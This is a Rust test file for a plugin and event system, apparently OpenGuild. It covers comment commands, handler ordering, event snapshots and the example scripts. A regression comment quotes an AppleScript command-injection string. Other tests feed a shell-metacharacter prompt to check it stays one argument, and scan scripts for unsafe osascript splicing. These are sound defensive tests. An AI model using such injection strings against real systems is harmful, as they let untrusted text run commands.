    let err = crate::ops::comments::add_comment_entry(
        &store,
        &q.quest_id,
        "admin".into(),
        "/session".into(),
        None,
        false,
    )
    .await
    .unwrap_err();
    assert!(
        matches!(&err, crate::error::AppError::Instead(m) if m == "세션을 엽니다"),
        "{err:?}"
    );
    crate::ops::comments::add_comment_entry(
        &store,
        &q.quest_id,
        "admin".into(),
        "보통 글".into(),
        None,
        false,
    )
    .await
    .unwrap();
    let all = crate::ops::comments::list_comment_entries(&store, &q.quest_id).unwrap();
    assert_eq!(all.len(), 1, "{all:?}");
    assert_eq!(all[0].body, "보통 글");

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 첫 일감에서 멈춰 서는 전달 — 뒤의 일감이 **늦게** 돌게 만든다.
struct HeldProbe {
    hold: std::sync::Mutex<Option<std::sync::mpsc::Receiver<()>>>,
    seen: std::sync::Mutex<Vec<(String, serde_json::Value)>>,
}
impl runtime::Delivery for HeldProbe {
    fn deliver(
        &self,
        _p: &Plugin,
        _a: &Action,
        e: &crate::events::Event,
        b: &serde_json::Value,
        _v: &std::collections::BTreeMap<String, String>,
    ) -> Result<(), String> {
        if e.name == crate::events::names::QUEST_CREATED {
            if let Some(rx) = self.hold.lock().unwrap().take() {
                let _ = rx.recv_timeout(std::time::Duration::from_secs(10));
            }
            return Ok(());
        }
        self.seen
            .lock()
            .unwrap()
            .push((e.name.to_string(), b.clone()));
        Ok(())
    }
}

/// **`with` 는 변경 순간의 모습이다.** 줄은 잠금이 풀린 뒤(다른 스레드)에 돌므로, 그때 파일을 읽으면
/// 그사이 다른 변경이 고친 모습을 본다. 댓글을 단 순간의 제목이 가야 한다.
#[tokio::test]
async fn a_line_sees_the_subject_as_it_was_when_the_change_happened() {
    let manifest = format!(
        "name = \"gate\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n{OUT}[actions.hold.post]\n    url = \"https://example.test/hold\"\n\n[[handlers]]\n    post   = [\"quest.created\"]\n    action = \"hold\"\n\n[[handlers]]\n    post = [\"comment.added\"]\n    with = [\"subject\"]\n    call = \"h\"\n"
    );
    let (g, home, store) = guild_with(
        "with-snapshot",
        &manifest,
        r#"fn h(e, q) { send("out", q.title) }"#,
    )
    .await;
    let (tx, rx) = std::sync::mpsc::channel();
    let probe = std::sync::Arc::new(HeldProbe {
        hold: std::sync::Mutex::new(Some(rx)),
        seen: Default::default(),
    });
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        store.install_plugins(Scope::Cli, probe.clone());
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
    }

    // 1) 만들기 — 이 일감이 전달 스레드를 붙잡는다.
    let q = crate::ops::quests::create_quest(&store, quest_req("원래 제목"))
        .await
        .unwrap();
    // 2) 댓글 — 일감은 줄에 선다. 연결 데이터(제목)는 지금 읽혀야 한다.
    crate::ops::comments::add_comment_entry(
        &store,
        &q.quest_id,
        "admin".into(),
        "질문".into(),
        None,
        false,
    )
    .await
    .unwrap();
    // 3) 그사이 제목이 바뀐다.
    crate::ops::quests::update_quest(
        &store,
        q.id,
        crate::models::UpdateQuestRequest {
            title: Some("바뀐 제목".into()),
            description: None,
            urgency: None,
            ..Default::default()
        },
    )
    .await
    .unwrap();
    // 4) 이제야 댓글 줄이 돈다.
    tx.send(()).unwrap();
    assert!(store.drain_events(std::time::Duration::from_secs(10)));

    let seen = probe.seen.lock().unwrap().clone();
    let got: Vec<&serde_json::Value> = seen
        .iter()
        .filter(|(n, _)| n == "comment.added")
        .map(|(_, b)| b)
        .collect();
    assert_eq!(got, vec![&serde_json::json!("원래 제목")], "{seen:?}");

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-432: **남의 변경이 끝나도 내 기다리는 줄은 돌지 않는다.** 문서 잠금이면 두 변경이 동시에 잠금을
/// 쥔다 — 먼저 끝난 쪽이 줄을 통째로 돌리면, 아직 잠금을 쥔 변경의 줄이 그 잠금 안에서 돈다(BUG-339).
#[tokio::test]
async fn another_change_finishing_does_not_run_my_waiting_lines() {
    let manifest = format!(
        "name = \"gate\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n{OUT}\n[[handlers]]\n    post = [\"quest.created\"]\n    call = \"h\"\n    wait = true\n"
    );
    let (g, home, store, probe) = guild_probed(
        "wait-per-task",
        &manifest,
        r#"fn h(e) { send("out", e.quest.id) }"#,
    )
    .await;

    let (queued_tx, queued_rx) = tokio::sync::oneshot::channel();
    let (release_tx, release_rx) = tokio::sync::oneshot::channel::<()>();
    let mine = store.clone();
    let holder = tokio::spawn(async move {
        let g = mine
            .lock_docs(&[crate::lock::DocKey::quest("DEV-001")])
            .await
            .unwrap();
        mine.emit_post(
            crate::events::names::QUEST_CREATED,
            || serde_json::json!({ "quest": { "id": "DEV-001" } }),
        );
        queued_tx.send(()).unwrap();
        release_rx.await.unwrap();
        drop(g);
    });
    queued_rx.await.unwrap();

    // 다른 문서를 고친 변경이 끝난다 — 내 줄을 건드리면 안 된다.
    let other = store.clone();
    tokio::spawn(async move {
        let g = other
            .lock_docs(&[crate::lock::DocKey::quest("DEV-002")])
            .await
            .unwrap();
        drop(g);
    })
    .await
    .unwrap();
    assert!(
        probe.seen().is_empty(),
        "남의 변경이 끝나며 내 줄을 돌렸다: {:?}",
        probe.seen()
    );

    // 내가 풀면 돈다.
    release_tx.send(()).unwrap();
    holder.await.unwrap();
    let seen = probe.seen();
    assert_eq!(seen.len(), 1, "{seen:?}");

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-469: 같은 댓글 명령을 잡는 플러그인 둘 — `name` 이 다른 두 폴더를 길드에 둔다. `extra_a` 는 앞 플러그인 정의 맨
/// 위에 덧붙일 줄(`run_after = [...]` 따위).
async fn two_command_plugins(label: &str, extra_a: &str) -> (PathBuf, PathBuf, crate::Store) {
    let home = fresh_tmp(&format!("{label}-home"));
    let g = fresh_tmp(label);
    crate::repo::seed_guild_dir(&g).unwrap();
    for (name, extra, reply) in [("a-first", extra_a, "A"), ("b-second", "", "B")] {
        let dir = plugins_dir(&g).join(name);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join(MANIFEST),
            format!(
                "name = \"{name}\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\n{extra}\n\n\
                 [[handlers]]\n    pre     = [\"comment.added\"]\n    command = \"${{COMMAND}}\"\n    call    = \"cmd\"\n\n\
                 [[inputs]]\n    key     = \"COMMAND\"\n    label   = \"명령\"\n    type    = \"text\"\n    default = \"/session\"\n"
            ),
        )
        .unwrap();
        std::fs::write(
            dir.join("main.rhai"),
            format!(r#"fn cmd(e) {{ #{{ instead: "{reply}" }} }}"#),
        )
        .unwrap();
    }
    let store = crate::Store::open(&g).await.unwrap();
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins(Scope::Cli, std::sync::Arc::new(runtime::DropDelivery));
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
        assert!(l.errors.is_empty(), "{:?}", l.errors);
        assert_eq!(l.active.len(), 2);
    }
    (g, home, store)
}

async fn instead_of(store: &crate::Store, body: &str) -> Option<String> {
    let q = crate::ops::quests::create_quest(store, quest_req("퀘스트"))
        .await
        .unwrap();
    match crate::ops::comments::add_comment_entry(
        store,
        &q.quest_id,
        "admin".into(),
        body.into(),
        None,
        false,
    )
    .await
    {
        Err(crate::error::AppError::Instead(m)) => Some(m),
        Err(e) => panic!("{e:?}"),
        Ok(_) => None,
    }
}

/// DEV-469: 같은 명령을 둘이 잡으면 **읽은 순서(폴더 이름순)의 앞**이 대신 처리하고 뒤는 안 돈다. 명령이 아닌 댓글은
/// 둘 다 안 건드린다(`command` 가 거른다).
#[tokio::test]
async fn the_first_plugin_handles_a_shared_command_and_the_rest_do_not_run() {
    let (g, home, store) = two_command_plugins("cmd-shared", "").await;
    assert_eq!(instead_of(&store, " /session ").await.as_deref(), Some("A"));
    assert_eq!(instead_of(&store, "보통 글").await, None);
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-469: `run_after` 로 플러그인끼리의 순서를 바꾼다 — 이름이 앞이어도 뒤에 돈다.
#[tokio::test]
async fn run_after_puts_another_plugin_first() {
    let (g, home, store) = two_command_plugins("cmd-after", "run_after = [\"b-second\"]").await;
    assert_eq!(instead_of(&store, "/session").await.as_deref(), Some("B"));
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-469: 겹치는 명령은 화면(`status`)과 `plugin check` 가 경고한다 — 걸린 두 플러그인 모두에.
#[tokio::test]
async fn a_shared_command_is_a_warning_on_screen_and_in_check() {
    let (g, home, store) = two_command_plugins("cmd-warn", "").await;
    let _guard = env_lock();
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let st = view::status(&store, Scope::Cli, true).unwrap();
    let reports = check::check_guild(&g);
    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    assert_eq!(st.warnings.len(), 1, "{:?}", st.warnings);
    assert!(
        st.warnings[0].contains("/session") && st.warnings[0].contains("a-first, b-second"),
        "{:?}",
        st.warnings
    );
    assert_eq!(reports.len(), 2);
    for r in &reports {
        assert!(
            r.warnings.iter().any(|w| w.contains("/session")),
            "{}: {:?}",
            r.name,
            r.warnings
        );
    }
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-469: 명령이 다르면 경고하지 않는다.
#[test]
fn different_commands_are_not_a_warning() {
    let g = fresh_tmp("cmd-differ");
    let home = fresh_tmp("cmd-differ-home");
    for (name, cmd) in [("a", "/one"), ("b", "/two")] {
        let dir = plugins_dir(&g).join(name);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join(MANIFEST),
            format!("name = \"{name}\"\nscope = [\"cli\"]\n\n[[handlers]]\n    post    = [\"comment.added\"]\n    command = \"{cmd}\"\n    action  = {{ post = {{ url = \"https://example.com\" }} }}\n"),
        )
        .unwrap();
    }
    let _guard = env_lock();
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let l = load_all(&g);
    let w = order::cross_warnings(&l.needs_consent);
    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    assert!(l.errors.is_empty(), "{:?}", l.errors);
    assert_eq!(l.needs_consent.len(), 2);
    assert!(w.is_empty(), "{w:?}");
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-469: `command` 는 `comment.added` 만 보는 줄에, 플러그인 순서는 **다른** 플러그인에.
#[test]
fn command_and_plugin_order_are_checked_at_load() {
    let line = |head: &str, on: &str| {
        format!(
            "name = \"x\"\nscope = [\"cli\"]\n{head}\n\n[[handlers]]\n    post    = [\"{on}\"]\n    command = \"/go\"\n    action  = {{ post = {{ url = \"https://example.com\" }} }}\n"
        )
    };
    let parse = |s: String| -> AppResult<PluginDef> {
        let d: PluginDef = toml::from_str(&s).unwrap();
        validate(&d).map(|_| d)
    };
    assert!(parse(line("", "comment.added")).is_ok());
    let e = parse(line("", "quest.created")).unwrap_err().to_string();
    assert!(e.contains("comment.added"), "{e}");
    let e = parse(line("", "comment.*")).unwrap_err().to_string();
    assert!(e.contains("comment.added"), "{e}");
    let e = parse(line("run_after = [\"x\"]", "comment.added"))
        .unwrap_err()
        .to_string();
    assert!(e.contains("run_after"), "{e}");
    // 없는 플러그인 이름은 괜찮다 — 이 길드에 없을 수 있다.
    assert!(parse(line("run_before = [\"nobody\"]", "comment.added")).is_ok());
}

/// DEV-471: 예제 플러그인의 **시험 파일도** 통과해야 한다 — `plugin test` 를 사람이 돌릴 때만 보던 것을 여기서 본다.
/// 예제를 고치고 시험을 안 고치면(또는 그 반대) 사용자가 복사한 첫날 빨간 줄을 본다.
#[test]
fn shipped_example_tests_pass() {
    let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../examples/plugins");
    let mut ran = 0;
    let mut entries: Vec<_> = std::fs::read_dir(&src)
        .unwrap()
        .flatten()
        .map(|e| e.path())
        .collect();
    entries.sort();
    for dir in entries {
        if !dir.join("main.test.rhai").is_file() {
            continue;
        }
        let def = read_def(&dir.join(MANIFEST)).unwrap();
        let (compiled, script_src, imports) = compile_script_at(&dir, &def).unwrap();
        if let Some(s) = &compiled {
            s.set_guild(&dir);
        }
        let p = Plugin {
            def,
            imports,
            dir: dir.clone(),
            guild_root: dir.clone(),
            compiled,
            script_src,
            folder: Default::default(),
            source: None,
            runtime: None,
        };
        let results = testing::run_tests(&p).unwrap();
        assert!(
            !results.is_empty(),
            "{}: 시험이 하나도 안 돌았다",
            dir.display()
        );
        for r in &results {
            assert!(
                r.failure.is_none(),
                "{} {} — {:?}",
                dir.display(),
                r.name,
                r.failure
            );
        }
        ran += 1;
    }
    assert!(ran >= 4, "시험 파일이 있는 예제가 {ran}개뿐이다");
}

/// DEV-464: 비어 있으면 못 도는 값은 동작(`${KEY}`)과 댓글 명령(`command`)이 쓰는 것뿐이다 — 스크립트만 읽는 값은
/// 비워 둬도 된다(claude-session 의 '세션 폴더' 는 비우면 길드 폴더를 쓴다).
#[test]
fn only_action_and_command_values_are_required() {
    let src =
        std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../examples/plugins/claude-session");
    let def = read_def(&src.join(MANIFEST)).unwrap();
    let req = def.required_keys();
    assert!(req.contains("COMMAND"), "{req:?}");
    assert!(!req.contains("PROJECT_DIR"), "{req:?}");
    assert!(!req.contains("REPLY"), "{req:?}");
    // 동작의 헤더에 쓴 값은 있어야 한다.
    let d = post_with_header("Authorization", "Bearer ${TOKEN}");
    assert!(d.required_keys().contains("TOKEN"));
}

/// BUG-387: 예제 셸 스크립트는 길드 글(제목 · 본문)을 **명령 글자 안에 끼워 넣지 않는다** — 인자나 stdin 으로 넘긴다.
/// `osascript -e "display notification \"$body\""` 는 제목에 `" & (do shell script "…") & "` 를 쓴 사람이 이 기계에서
/// 명령을 돌리게 했다(desktop-notify). 길드 내용은 git · 서버로 남이 쓴다.
// DEV-464: wt 는 CreateProcess 로 띄워 npm 으로 깐 claude(claude.cmd)를 못 찾는다 — 파워셸을 거친다.
#[test]
fn claude_session_opens_wt_through_powershell() {
    let src = std::fs::read_to_string(
        std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../examples/plugins/claude-session/open.ps1"),
    )
    .unwrap();
    let line = src
        .lines()
        .find(|l| l.contains("Start-Process wt.exe"))
        .unwrap();
    assert!(
        line.contains("'powershell', '-NoExit', '-Command', 'claude'"),
        "{line}"
    );
}

/// DEV-464: 새로 만드는 세션은 '첫 메시지'를 받아 자기가 어느 문서의 세션인지 알고 시작한다. 그 글은 명령 글자에 끼워
/// 넣지 않는다(BUG-387) — 임시 파일로 건네고, 열린 셸이 읽어 인자 하나로 넘긴 뒤 지운다.
#[cfg(unix)]
#[test]
fn claude_session_sends_first_prompt_to_new_session_only_as_one_argument() {
    use std::io::Write;
    use std::os::unix::fs::PermissionsExt;
    let script = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../examples/plugins/claude-session/open.sh");
    let tmp = std::env::temp_dir().join(format!("og-claude-session-{}", crate::test_seq()));
    let bin = tmp.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let fake = bin.join("claude");
    std::fs::write(
        &fake,
        "#!/bin/sh\nfor a in \"$@\"; do printf 'ARG[%s]\\n' \"$a\"; done\n",
    )
    .unwrap();
    std::fs::set_permissions(&fake, std::fs::Permissions::from_mode(0o755)).unwrap();
    let dry = |prompt: Option<&str>| {
        let mut cmd = std::process::Command::new("sh");
        cmd.arg(&script)
            .env("CLAUDE_CONFIG_DIR", tmp.join("home"))
            .env("PROJECT_DIR", &tmp)
            .env("CLAUDE_SESSION_DRY_RUN", "1")
            .env_remove("FIRST_PROMPT")
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped());
        if let Some(p) = prompt {
            cmd.env("FIRST_PROMPT", p);
        }
        let mut child = cmd.spawn().unwrap();
        child
            .stdin
            .take()
            .unwrap()
            .write_all(br#"{"name":"BUG-002"}"#)
            .unwrap();
        let out = child.wait_with_output().unwrap();
        assert!(out.status.success());
        String::from_utf8(out.stdout).unwrap().trim().to_string()
    };
    let run = |line: &str| {
        let path = format!(
            "{}:{}",
            bin.display(),
            std::env::var("PATH").unwrap_or_default()
        );
        let out = std::process::Command::new("sh")
            .arg("-c")
            .arg(line)
            .env("PATH", path)
            .output()
            .unwrap();
        String::from_utf8(out.stdout).unwrap()
    };

    let tricky = "{ID} 의 본문을 읽어라 — it's $HOME `id` \"q\"";
    let line = dry(Some(tricky));
    assert!(!line.contains("본문"), "글이 명령 글자에 들어갔다: {line}");
    let args = run(&line);
    assert_eq!(
        args,
        "ARG[-n]\nARG[BUG-002]\nARG[BUG-002 의 본문을 읽어라 — it's $HOME `id` \"q\"]\n"
    );
    let left: Vec<_> = std::fs::read_dir(std::env::temp_dir())
        .unwrap()
        .flatten()
        .filter(|e| {
            line.contains(&*e.file_name().to_string_lossy())
                && e.file_name()
                    .to_string_lossy()
                    .starts_with("claude-session.")
        })
        .collect();
    assert!(left.is_empty(), "임시 파일이 남았다");

    // 비우면 예전처럼 이름만.
    assert_eq!(run(&dry(None)), "ARG[-n]\nARG[BUG-002]\n");
    let _ = std::fs::remove_dir_all(&tmp);
}

/// DEV-464: 윈도우 쪽도 첫 메시지를 명령 글자에 넣지 않고 임시 파일에서 읽는다.
#[test]
fn claude_session_ps1_reads_first_prompt_from_a_file() {
    let src = std::fs::read_to_string(
        std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../examples/plugins/claude-session/open.ps1"),
    )
    .unwrap();
    let add = src
        .lines()
        .find(|l| l.trim_start().starts_with("$claude +="))
        .expect("첫 메시지를 인자에 더하는 줄");
    assert!(
        add.contains("Get-Content -Raw -Encoding UTF8 -LiteralPath"),
        "{add}"
    );
    assert!(
        !add.contains("FIRST_PROMPT"),
        "글을 명령에 직접 넣는다: {add}"
    );
    assert!(
        src.is_ascii(),
        "open.ps1 은 ASCII 만 — 윈도우 PowerShell 5.1 이 지역 코드 페이지로 읽는다"
    );
}

#[test]
fn shipped_scripts_do_not_splice_text_into_applescript() {
    let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../examples/plugins");
    let mut bad = Vec::new();
    for dir in std::fs::read_dir(&src).unwrap().flatten() {
        for f in std::fs::read_dir(dir.path())
            .into_iter()
            .flatten()
            .flatten()
        {
            let p = f.path();
            if p.extension().is_none_or(|e| e != "sh") {
                continue;
            }
            for (i, line) in std::fs::read_to_string(&p).unwrap().lines().enumerate() {
                // 큰따옴표로 감싼 -e 글자 안에 $변수 — 셸이 먼저 풀어 AppleScript 코드가 된다.
                if let Some(rest) = line.split("osascript -e \"").nth(1)
                    && rest.contains('$')
                {
                    bad.push(format!("{}:{}", p.display(), i + 1));
                }
            }
        }
    }
    assert!(
        bad.is_empty(),
        "AppleScript 글자에 변수를 끼워 넣는다: {bad:?}"
    );
}

/// DEV-479: `ask()` 로 사람의 답을 기다린 시간은 줄의 시한에 세지 않는다 — 늦게 "예" 했다고 막히면 안 된다.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn waiting_for_an_answer_does_not_count_against_the_time_limit() {
    struct Slow;
    impl guild::Notifier for Slow {
        fn notify(&self, _: &str, _: &str) -> Result<(), String> {
            Ok(())
        }
        fn ask(
            &self,
            _: &str,
            text: &str,
            _: &guild::AskOptions,
            _: Option<&str>,
        ) -> Result<bool, String> {
            std::thread::sleep(std::time::Duration::from_millis(400));
            Ok(!text.contains("아니요"))
        }
    }
    let home = fresh_tmp("ask-slow-home");
    let g = fresh_tmp("ask-slow");
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("gate");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        "name = \"gate\"\nscope = [\"cli\"]\nscripts = [\"main.rhai\"]\npermissions = [\"ask\"]\n\n[[handlers]]\npre = [\"quest.created\"]\ncall = \"guard\"\ntimeout_ms = 100\non_error = \"block\"\n",
    )
    .unwrap();
    std::fs::write(
        dir.join("main.rhai"),
        "fn guard(e) { if !ask(e.quest.title) { \"그만뒀습니다\" } }",
    )
    .unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins_with(
            Scope::Cli,
            std::sync::Arc::new(runtime::DropDelivery),
            std::sync::Arc::new(Slow),
        );
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
        assert!(l.errors.is_empty(), "{:?}", l.errors);
    }
    crate::ops::quests::create_quest(&store, quest_req("늦은 예"))
        .await
        .expect("400ms 기다린 '예' 가 100ms 시한에 막혔다");
    let err = crate::ops::quests::create_quest(&store, quest_req("늦은 아니요"))
        .await
        .unwrap_err()
        .to_string();
    assert!(err.contains("그만뒀습니다"), "{err}");
    assert!(
        store.plugin_problems().iter().all(|p| !p.contains("100ms")),
        "{:?}",
        store.plugin_problems()
    );
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-489: 길드에 들어감 · 커스텀 이벤트 — 이름으로 구독한 줄만 받고, `*` 로 다 받는 줄에는 안 간다.
/// 커스텀은 `fire_custom` 으로만 일어나고, 받은 줄이 끝날 때까지 기다린 뒤 알림이 다 와 있다.
#[tokio::test]
async fn entered_and_custom_events_reach_only_the_lines_that_name_them() {
    #[derive(Default)]
    struct Said(std::sync::Mutex<Vec<String>>);
    impl super::guild::Notifier for Said {
        fn notify(&self, plugin: &str, text: &str) -> Result<(), String> {
            self.0.lock().unwrap().push(format!("{plugin}: {text}"));
            Ok(())
        }
    }
    let home = fresh_tmp("fire-home");
    let g = fresh_tmp("fire");
    crate::repo::seed_guild_dir(&g).unwrap();
    for (name, manifest, script) in [
        (
            "todo",
            r#"
name        = "todo"
scope       = ["cli"]
scripts     = ["main.rhai"]
permissions = ["notify"]

[[handlers]]
    id   = "show"
    post = ["guild.entered", "custom.todo"]
    when = { "data.who" = "agent" }
    call = "show"

[[handlers]]
    id   = "entered"
    post = ["guild.*"]
    call = "entered"
"#,
            r#"
        fn show(e) { notify(`할 일 3건 (${e.event})`); }
        fn entered(e) { notify(`들어옴 ${e.via}`); }
        "#,
        ),
        (
            "all",
            r#"
name        = "all"
scope       = ["cli"]
scripts     = ["main.rhai"]
permissions = ["notify"]

[[handlers]]
    post = ["*", "*.created"]
    call = "any"
"#,
            r#"
        fn any(e) { notify(`바뀜 ${e.event}`); }
        "#,
        ),
    ] {
        let dir = plugins_dir(&g).join(name);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join(MANIFEST), manifest).unwrap();
        std::fs::write(dir.join("main.rhai"), script).unwrap();
    }
    let store = crate::Store::open(&g).await.unwrap();
    let said = std::sync::Arc::new(Said::default());
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins_with(
            Scope::Cli,
            std::sync::Arc::new(runtime::DropDelivery),
            said.clone(),
        );
        assert_eq!(l.active.len(), 2, "{:?}", l.errors);
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
    }
    use crate::events::{fire, origin::Origin};
    let wait = std::time::Duration::from_secs(10);
    let take = || std::mem::take(&mut *said.0.lock().unwrap());

    // 커스텀 — 조건(`data.who`)까지 맞는 줄만. 기다렸으니 알림이 이미 와 있다.
    let f = fire::fire_custom(
        &store,
        "custom.todo",
        serde_json::json!({ "who": "agent" }),
        Origin::user(),
        wait,
    )
    .unwrap();
    assert!(f.listened && f.finished && f.problems.is_empty(), "{f:?}");
    assert_eq!(take(), vec!["todo: 할 일 3건 (custom.todo)".to_string()]);
    let f = fire::fire_custom(
        &store,
        "custom.todo",
        serde_json::json!({}),
        Origin::user(),
        wait,
    )
    .unwrap();
    assert!(f.listened);
    assert!(take().is_empty(), "조건이 안 맞으면 안 돈다");
    // 아무도 안 받는 이름.
    let f = fire::fire_custom(
        &store,
        "custom.none",
        serde_json::Value::Null,
        Origin::user(),
        wait,
    )
    .unwrap();
    assert!(!f.listened);
    // 내장 이벤트 · 틀린 이름은 일으킬 수 없다.
    for bad in ["quest.created", "guild.entered", "custom.Todo", "todo"] {
        assert!(
            fire::fire_custom(&store, bad, serde_json::Value::Null, Origin::user(), wait).is_err(),
            "{bad}"
        );
    }

    // 들어감 — 이름(`guild.entered`, `guild.*`)으로 구독한 줄만. `*` 줄은 안 받는다.
    fire::fire_entered(&store, "app", Origin::user());
    assert!(store.drain_events(wait));
    let mut got = take();
    got.sort();
    assert_eq!(
        got,
        vec!["todo: 들어옴 app".to_string()],
        "show 는 조건(data.who)이 안 맞는다"
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-489: 들어감 · 커스텀 구독의 적재 검사 — 이름은 받아들이고, 없는 `pre` 단계는 막는다.
#[test]
fn entered_and_custom_subscriptions_are_checked_at_load() {
    let def = |pat: &str| {
        toml::from_str::<PluginDef>(&format!(
            r#"
name  = "p"
scope = ["cli"]
[actions.out.post]
    url = "https://x.test"
[[handlers]]
    {pat}
    action = "out"
"#
        ))
        .unwrap()
    };
    for ok in [
        r#"post = ["guild.entered"]"#,
        r#"post = ["guild.*"]"#,
        r#"post = ["custom.todo"]"#,
        r#"post = ["custom.*"]"#,
        r#"post = ["custom.todo"]
    when = { "data.kind" = "x" }"#,
        r#"post = ["guild.entered"]
    when = { via = "app" }"#,
    ] {
        validate(&def(ok)).unwrap_or_else(|e| panic!("{ok}: {e}"));
    }
    for bad in [
        r#"pre = ["guild.entered"]"#,
        r#"pre = ["custom.todo"]"#,
        r#"post = ["custom.Todo"]"#,
        r#"post = ["custom.todo"]
    when = { "quest.id" = "x" }"#,
    ] {
        assert!(validate(&def(bad)).is_err(), "{bad}");
    }
}
